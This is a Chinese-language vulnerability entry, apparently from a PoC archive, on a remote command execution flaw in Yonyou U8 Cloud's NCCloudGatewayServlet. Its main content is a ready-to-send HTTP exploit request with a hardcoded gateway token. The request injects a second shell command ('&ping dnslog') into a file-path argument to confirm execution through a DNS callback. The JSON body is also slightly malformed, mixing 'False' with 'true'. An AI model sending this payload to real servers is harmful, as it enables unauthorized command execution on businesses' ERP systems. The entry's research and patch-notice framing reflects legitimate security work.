---
title: 用友 U8 Cloud NCCloudGatewayServlet 命令执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: 用友
product: 用友U8 Cloud
published: '2025-09-24 19:44:23'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/19e3953b-0379-4a5c-aaa1-295585889f3b
biupoc_url: https://poc.biu.life/ti/M1tnwP4D4ftTOAQItTlv7i3qh_11TWFo7mN2mKg4eI7b1S5UJfMw5E0hfUtYNPVlyn2oBXcx2-WiRW3jWeOuCPslyIbWjNhCn-uNV-3M1Q
references:
- https://zhuanlan.zhihu.com/p/1964729516447494227
- https://comate.baidu.com/zh/page/g2tn5f7u8qi
- https://zhuanlan.zhihu.com/p/1956060040894067034
- https://cn-sec.com/archives/5109706.html
- https://cn-sec.com/archives/4588488.html
- https://www.cnblogs.com/Domren/articles/19121519
- https://www.cnblogs.com/hongzh0/p/19532307
- https://dev.to/sharon_42e16b8da44dabde6d/remote-code-execution-flaw-found-in-yonyou-u8-cloud-all-versions-affected-2a50
---

# 用友 U8 Cloud NCCloudGatewayServlet 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/M1tnwP4D4ftTOAQItTlv7i3qh_11TWFo7mN2mKg4eI7b1S5UJfMw5E0hfUtYNPVlyn2oBXcx2-WiRW3jWeOuCPslyIbWjNhCn-uNV-3M1Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：用友U8 Cloud
- **收录日期**：2025-09-24 19:44:23
- **PoC 状态**：Public

## 描述

U8 cloud是用友推出的新一代云ERP，主要聚焦成长型、创新型企业，提供企业级云ERP整体解决方案。2025年9月24日，用友安全中心发布关于U8cloud所有版本NCCloudGatewayServlet接口存在命令执行漏洞的安全公告。攻击者通过易受攻击的代码，达到命令执行的效果，导致系统被攻击与控制。建议受影响的用户及时更新补丁进行修复。

## PoC

```http
POST /service/NCCloudGatewayServlet HTTP/1.1
Content-Type: application/json
Host: 
Gatewaytoken: TJ6RT-3FVCB-DPYP8-XF7QM-96FV3

{
    "accountCode": "U8cloud",
    "groupCode": "123",
    "user": "admin",
    "serviceInfo": {
        "serviceClassName": "com.ufida.zior.console.IActionInvokeService",
        "serviceMethodName": "exec",
        "serviceMethodArgInfo": [
            {
                "argType": {
                    "body": "java.lang.String"
                },
                "argValue": {
                    "body": "nc.bs.pub.util.ProcessFileUtils"
                },
                "agg": False,
                "isArray": False,
                "isPrimitive": true
            },
            {
                "argType": {
                    "body": "java.lang.String"
                },
                "argValue": {
                    "body": "openFile"
                },
                "agg": False,
                "isArray": False,
                "isPrimitive": true
            },
            {
                "argType": {
                    "body": "java.lang.String"
                },
                "argValue": {
                    "body": "webapps\\u8c_web\\app.html\"&ping dnslog"
                },
                "agg": False,
                "isArray": False,
                "isPrimitive": True
            }
        ]
    }
}
```

独立文件：[`pocs/2025/2025_用友-u8-cloud-nccloudgatewayservlet-命令执行漏洞.http`](../../pocs/2025/2025_用友-u8-cloud-nccloudgatewayservlet-命令执行漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/19e3953b-0379-4a5c-aaa1-295585889f3b
- https://zhuanlan.zhihu.com/p/1964729516447494227
- https://comate.baidu.com/zh/page/g2tn5f7u8qi
- https://zhuanlan.zhihu.com/p/1956060040894067034
- https://cn-sec.com/archives/5109706.html
- https://cn-sec.com/archives/4588488.html
- https://www.cnblogs.com/Domren/articles/19121519
- https://www.cnblogs.com/hongzh0/p/19532307
- https://dev.to/sharon_42e16b8da44dabde6d/remote-code-execution-flaw-found-in-yonyou-u8-cloud-all-versions-affected-2a50
